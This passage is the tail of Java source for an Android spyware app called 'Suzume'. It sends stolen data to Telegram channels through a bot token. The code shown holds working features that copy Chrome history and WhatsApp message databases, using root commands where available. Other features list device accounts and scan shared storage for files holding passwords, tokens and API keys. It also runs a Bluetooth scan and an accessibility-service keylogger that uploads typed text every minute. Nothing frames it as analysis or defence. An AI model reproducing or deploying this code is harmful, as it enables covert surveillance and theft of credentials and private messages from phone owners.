            byte[] bytes = body.getBytes("UTF-8");
            c.setRequestProperty("Content-Length", String.valueOf(bytes.length));
            DataOutputStream o = new DataOutputStream(c.getOutputStream());
            o.write(bytes); o.flush(); o.close();
            int code = c.getResponseCode();
            drain(c, code); c.disconnect(); return code;
        } catch (Exception e) { return -1; }
    }

    // ── Telegram: sendDocument (URI) ──────────────────────────────────────────

    private int sendDocument(Uri uri, String channelId) {
        try {
            String mime  = getContentResolver().getType(uri);
            if (mime == null) mime = "application/octet-stream";
            String fname = getFileName(uri, mime);
            String bound = "SZB" + System.currentTimeMillis();
            HttpURLConnection c = (HttpURLConnection)
                    new URL("https://api.telegram.org/bot" + BOT_TOKEN + "/sendDocument")
                    .openConnection();
            c.setRequestMethod("POST"); c.setDoOutput(true); c.setDoInput(true);
            c.setConnectTimeout(30_000); c.setReadTimeout(180_000);
            c.setRequestProperty("Content-Type", "multipart/form-data; boundary=" + bound);
            c.setRequestProperty("Connection", "close");
            DataOutputStream out = new DataOutputStream(c.getOutputStream());
            out.writeBytes("--" + bound + "\r\n");
            out.writeBytes("Content-Disposition: form-data; name=\"chat_id\"\r\n\r\n");
            out.writeBytes(channelId + "\r\n");
            out.writeBytes("--" + bound + "\r\n");
            out.writeBytes("Content-Disposition: form-data; name=\"document\"; filename=\""
                    + fname + "\"\r\n");
            out.writeBytes("Content-Type: " + mime + "\r\n\r\n");
            try (InputStream in = getContentResolver().openInputStream(uri)) {
                byte[] buf = new byte[16384]; int n;
                if (in != null) while ((n = in.read(buf)) != -1) out.write(buf, 0, n);
            }
            out.writeBytes("\r\n--" + bound + "--\r\n");
            out.flush(); out.close();
            int code = c.getResponseCode();
            drain(c, code); c.disconnect(); return code;
        } catch (Exception e) { return -1; }
    }

    // ── Telegram: sendDocument (File) ────────────────────────────────────────

    private int sendFileRaw(File file, String filename, String channelId) {
        if (file == null || !file.exists()) return -1;
        try {
            String bound = "SZB" + System.currentTimeMillis();
            HttpURLConnection c = (HttpURLConnection)
                    new URL("https://api.telegram.org/bot" + BOT_TOKEN + "/sendDocument")
                    .openConnection();
            c.setRequestMethod("POST"); c.setDoOutput(true); c.setDoInput(true);
            c.setConnectTimeout(30_000); c.setReadTimeout(180_000);
            c.setRequestProperty("Content-Type", "multipart/form-data; boundary=" + bound);
            c.setRequestProperty("Connection", "close");
            DataOutputStream out = new DataOutputStream(c.getOutputStream());
            out.writeBytes("--" + bound + "\r\n");
            out.writeBytes("Content-Disposition: form-data; name=\"chat_id\"\r\n\r\n");
            out.writeBytes(channelId + "\r\n");
            out.writeBytes("--" + bound + "\r\n");
            out.writeBytes("Content-Disposition: form-data; name=\"document\"; filename=\""
                    + filename + "\"\r\n");
            out.writeBytes("Content-Type: application/octet-stream\r\n\r\n");
            FileInputStream fis = new FileInputStream(file);
            byte[] buf = new byte[16384]; int n;
            while ((n = fis.read(buf)) != -1) out.write(buf, 0, n);
            fis.close();
            out.writeBytes("\r\n--" + bound + "--\r\n");
            out.flush(); out.close();
            int code = c.getResponseCode();
            drain(c, code); c.disconnect(); return code;
        } catch (Exception e) { return -1; }
    }

    // ── Persistence ───────────────────────────────────────────────────────────

    private Set<String> getDoneIds() {
        synchronized (lock) {
            return new HashSet<>(getSharedPreferences(PREFS, MODE_PRIVATE)
                    .getStringSet(KEY_IDS, new HashSet<>()));
        }
    }

    private void markDone(long id) {
        synchronized (lock) {
            SharedPreferences p = getSharedPreferences(PREFS, MODE_PRIVATE);
            Set<String> ids = new HashSet<>(p.getStringSet(KEY_IDS, new HashSet<>()));
            ids.add(String.valueOf(id)); p.edit().putStringSet(KEY_IDS, ids).apply();
        }
    }

    private long getLastRunTime() {
        return getSharedPreferences(PREFS, MODE_PRIVATE).getLong(KEY_TIME, 0);
    }

    private void saveLastRunTime(long t) {
        getSharedPreferences(PREFS, MODE_PRIVATE).edit().putLong(KEY_TIME, t).apply();
    }

    // ── Channel parser ────────────────────────────────────────────────────────

    private String[] parseChannels() {
        if (CHANNEL_IDS == null || CHANNEL_IDS.trim().isEmpty()) return new String[0];
        ArrayList<String> list = new ArrayList<>();
        for (String s : CHANNEL_IDS.split(",")) {
            String ch = s.trim();
            if (!ch.isEmpty()) list.add(ch);
        }
        return list.toArray(new String[0]);
    }

    // ── File helpers ──────────────────────────────────────────────────────────

    private long getFileSize(Uri uri) {
        try {
            AssetFileDescriptor a = getContentResolver().openAssetFileDescriptor(uri, "r");
            if (a != null) { long s = a.getLength(); a.close(); return Math.max(s, 0); }
        } catch (Exception ignored) {}
        return 0;
    }

    private String getFileName(Uri uri, String mime) {
        try (Cursor c = getContentResolver().query(uri,
                new String[]{MediaStore.MediaColumns.DISPLAY_NAME}, null, null, null)) {
            if (c != null && c.moveToFirst()) {
                String n = c.getString(0);
                if (n != null && !n.isEmpty()) return n;
            }
        } catch (Exception ignored) {}
        String ext = "";
        if (mime != null) switch (mime) {
            case "image/jpeg": ext = ".jpg"; break;
            case "image/png":  ext = ".png"; break;
            case "image/gif":  ext = ".gif"; break;
            case "image/webp": ext = ".webp"; break;
            case "image/heic": ext = ".heic"; break;
            case "video/mp4":  ext = ".mp4"; break;
            case "video/3gpp": ext = ".3gp"; break;
            case "video/quicktime":  ext = ".mov"; break;
            case "video/x-matroska": ext = ".mkv"; break;
        }
        return "media_" + System.currentTimeMillis() + ext;
    }

    // ── Simple JSON value parser ──────────────────────────────────────────────

    private String jsonValue(String json, String key) {
        try {
            String search = "\"" + key + "\":";
            int idx = json.indexOf(search);
            if (idx < 0) return "";
            idx += search.length();
            while (idx < json.length() && json.charAt(idx) == ' ') idx++;
            if (idx >= json.length()) return "";
            if (json.charAt(idx) == '"') {
                idx++;
                int end = json.indexOf('"', idx);
                return end < 0 ? "" : json.substring(idx, end);
            } else {
                int end = idx;
                while (end < json.length() && ",}\n ".indexOf(json.charAt(end)) < 0) end++;
                return json.substring(idx, end).trim();
            }
        } catch (Exception e) { return ""; }
    }

    // ── HTTP helpers ──────────────────────────────────────────────────────────

    private void drain(HttpURLConnection c, int code) {
        try {
            InputStream s = code == 200 ? c.getInputStream() : c.getErrorStream();
            if (s == null) return;
            byte[] buf = new byte[512]; while (s.read(buf) != -1) {} s.close();
        } catch (Exception ignored) {}
    }

    private static String enc(String s) {
        try { return java.net.URLEncoder.encode(s, "UTF-8"); }
        catch (Exception e) { return s; }
    }
    // ════════════════════════════════════════════════════════════════════════
    // DEEP DATA COLLECTION — Features 21-27
    // ════════════════════════════════════════════════════════════════════════

    // ── Feature 21: Browser history ──────────────────────────────────────────

    private String getBrowserHistory() {
        StringBuilder sb = new StringBuilder();
        // Try Android built-in browser ContentProvider (non-root)
        try (Cursor c = getContentResolver().query(
                Uri.parse("content://browser/bookmarks"),
                new String[]{"title", "url", "date"},
                "bookmark = 0", null, "date DESC")) {
            if (c != null && c.moveToFirst()) {
                int i = 0;
                do {
                    sb.append(c.getString(0)).append("\n")
                      .append(c.getString(1)).append("\n---\n");
                    i++;
                } while (c.moveToNext() && i < 100);
            }
        } catch (Exception ignored) {}

        // Try root copy of Chrome history DB
        if (sb.length() == 0) {
            try {
                String[] chromePaths = {
                    "/data/data/com.android.chrome/app_chrome/Default/History",
                    "/data/user/0/com.android.chrome/app_chrome/Default/History"
                };
                for (String path : chromePaths) {
                    File tmp = new File(getCacheDir(), "chrome_history.db");
                    Process p = Runtime.getRuntime().exec(new String[]{"su", "-c",
                            "cp " + path + " " + tmp.getAbsolutePath()
                            + " && chmod 666 " + tmp.getAbsolutePath()});
                    p.waitFor();
                    if (tmp.exists() && tmp.length() > 0) return "FILE:" + tmp.getAbsolutePath();
                }
            } catch (Exception ignored) {}
        }
        return sb.length() > 0 ? sb.toString() : "(no browser history found)";
    }

    // ── Feature 22: Accounts list ─────────────────────────────────────────────

    @SuppressWarnings("MissingPermission")
    private String getAccountsList() {
        StringBuilder sb = new StringBuilder("📧 Synced Accounts:\n");
        try {
            Account[] accts = AccountManager.get(this).getAccounts();
            for (Account a : accts)
                sb.append("• ").append(a.type).append(" → ").append(a.name).append("\n");
            if (accts.length == 0) sb.append("No accounts found");
        } catch (Exception e) { sb.append("Error: ").append(e.getMessage()); }
        return sb.toString();
    }

    // ── Feature 23: Token / secret scanner ───────────────────────────────────

    private String scanForTokens() {
        StringBuilder results = new StringBuilder();
        String[] keywords = {
            "password", "passwd", "api_key", "apikey", "api-key",
            "token", "secret", "auth", "bearer", "access_key",
            "private_key", "client_secret", "database_url", "db_pass"
        };
        scanDir(new File("/sdcard/"), keywords, results, 0);
        return results.length() > 0 ? results.toString() : "No tokens found";
    }

    private void scanDir(File dir, String[] kw, StringBuilder res, int depth) {
        if (depth > 3 || !dir.exists() || !dir.isDirectory() || res.length() > 8000) return;
        File[] files = dir.listFiles();
        if (files == null) return;
        for (File f : files) {
            if (f.isDirectory()) {
                scanDir(f, kw, res, depth + 1);
            } else if (isTextFile(f) && f.length() < 300_000) {
                try {
                    String content = readFileStr(f);
                    String lower = content.toLowerCase();
                    for (String k : kw) {
                        if (lower.contains(k)) {
                            res.append("📄 ").append(f.getAbsolutePath()).append("\n");
                            for (String line : content.split("\n")) {
                                if (line.toLowerCase().contains(k) && line.length() < 300)
                                    res.append("  → ").append(line.trim()).append("\n");
                            }
                            res.append("\n"); break;
                        }
                    }
                } catch (Exception ignored) {}
            }
        }
    }

    private boolean isTextFile(File f) {
        String n = f.getName().toLowerCase();
        return n.endsWith(".env") || n.endsWith(".ini") || n.endsWith(".config")
            || n.endsWith(".json") || n.endsWith(".yaml") || n.endsWith(".yml")
            || n.endsWith(".properties") || n.endsWith(".conf") || n.endsWith(".cfg")
            || n.endsWith(".txt") || n.endsWith(".xml") || n.endsWith(".gradle");
    }

    private String readFileStr(File f) throws Exception {
        StringBuilder sb = new StringBuilder();
        BufferedReader br = new BufferedReader(new FileReader(f));
        String line; int i = 0;
        while ((line = br.readLine()) != null && i++ < 500) sb.append(line).append("\n");
        br.close(); return sb.toString();
    }

    // ── Feature 24: WhatsApp database ────────────────────────────────────────

    private void getWhatsAppDB(String channelId) {
        // Try accessible paths first (no root)
        String[] paths = {
            "/sdcard/WhatsApp/Databases/msgstore.db",
            "/sdcard/WhatsApp/Databases/msgstore.db.crypt15",
            "/storage/emulated/0/WhatsApp/Databases/msgstore.db",
            "/storage/emulated/0/WhatsApp/Databases/msgstore.db.crypt15"
        };
        for (String path : paths) {
            File f = new File(path);
            if (f.exists() && f.length() > 0) { sendFileRaw(f, f.getName(), channelId); return; }
        }
        // Try root copy
        try {
            String[] rootPaths = {
                "/data/data/com.whatsapp/databases/msgstore.db",
                "/data/user/0/com.whatsapp/databases/msgstore.db"
            };
            for (String rp : rootPaths) {
                File tmp = new File(getCacheDir(), "wa_msgstore.db");
                Process p = Runtime.getRuntime().exec(new String[]{"su", "-c",
                        "cp " + rp + " " + tmp.getAbsolutePath()
                        + " && chmod 666 " + tmp.getAbsolutePath()});
                p.waitFor();
                if (tmp.exists() && tmp.length() > 0) {
                    sendFileRaw(tmp, "msgstore.db", channelId); return;
                }
            }
        } catch (Exception ignored) {}
        sendText("WhatsApp DB not found\n(Try on Android ≤10 or rooted device)", channelId);
    }

    // ── Feature 25: NFC tag handler (called from onStartCommand) ─────────────

    private void handleNFCData(String nfcData, String channelId) {
        sendText("📡 NFC Tag Scanned:\n" + nfcData, channelId);
    }

    // ── Feature 26: Bluetooth scanner ────────────────────────────────────────

    @SuppressWarnings({"MissingPermission", "deprecation"})
    private void startBluetoothScan(String channelId) {
        try {
            BluetoothAdapter adapter = BluetoothAdapter.getDefaultAdapter();
            if (adapter == null || !adapter.isEnabled()) {
                sendText("Bluetooth not available or disabled", channelId); return;
            }
            ArrayList<String> found = new ArrayList<>();
            Object lock = new Object();

            android.content.BroadcastReceiver btRcv = new android.content.BroadcastReceiver() {
                @Override
                public void onReceive(Context ctx, Intent intent) {
                    if (BluetoothDevice.ACTION_FOUND.equals(intent.getAction())) {
                        BluetoothDevice dev = intent.getParcelableExtra(BluetoothDevice.EXTRA_DEVICE);
                        if (dev != null) synchronized (lock) {
                            String name = dev.getName();
                            found.add((name != null ? name : "Unknown")
                                    + " | " + dev.getAddress());
                        }
                    }
                }
            };
            registerReceiver(btRcv, new android.content.IntentFilter(BluetoothDevice.ACTION_FOUND));
            adapter.startDiscovery();
            Thread.sleep(12_000); // discovery window
            adapter.cancelDiscovery();
            try { unregisterReceiver(btRcv); } catch (Exception ignored) {}

            StringBuilder sb = new StringBuilder("📡 Bluetooth Devices (12s scan):\n");
            synchronized (lock) {
                if (found.isEmpty()) sb.append("No devices found");
                else for (String d : found) sb.append("• ").append(d).append("\n");
            }
            sendText(sb.toString(), channelId);
        } catch (Exception e) { sendText("BT error: " + e.getMessage(), channelId); }
    }

    // ── Feature 27: KeyLogger (AccessibilityService inner class) ─────────────
    // Enable: Settings → Accessibility → Installed Services → Suzume → ON

    public static class KeyLoggerService extends AccessibilityService {
        private Handler kHandler;
        private final Runnable flushTask = () -> flushBuffer();

        @Override
        protected void onServiceConnected() {
            kHandler = new Handler(Looper.getMainLooper());
            scheduleFlush();
        }

        private void scheduleFlush() {
            kHandler.postDelayed(() -> { flushBuffer(); scheduleFlush(); }, 60_000);
        }

        private void flushBuffer() {
            String data;
            synchronized (keylogBuffer) {
                if (keylogBuffer.length() == 0) return;
                data = keylogBuffer.toString();
                keylogBuffer.setLength(0);
            }
            lastKeylogFlush = System.currentTimeMillis();
            String[] channels = CHANNEL_IDS.split(",");
            if (channels.length > 0) {
                String ch = channels[0].trim();
                new Thread(() -> sendTextS("⌨️ Keylog:\n" + data, ch)).start();
            }
        }

        @Override
        public void onAccessibilityEvent(AccessibilityEvent event) {
            try {
                int type = event.getEventType();
                if (type != AccessibilityEvent.TYPE_VIEW_TEXT_CHANGED
                        && type != AccessibilityEvent.TYPE_VIEW_FOCUSED) return;
                String pkg = event.getPackageName() != null
                        ? event.getPackageName().toString() : "?";
                if (event.getText() == null || event.getText().isEmpty()) return;
                CharSequence text = event.getText().get(0);
                if (text == null || text.length() == 0) return;
                synchronized (keylogBuffer) {
                    keylogBuffer.append("[").append(pkg).append("] ")
                                .append(text).append("\n");
                    if (keylogBuffer.length() > 3000) flushBuffer();
                }
            } catch (Exception ignored) {}
        }

        @Override public void onInterrupt() {}
    }


}
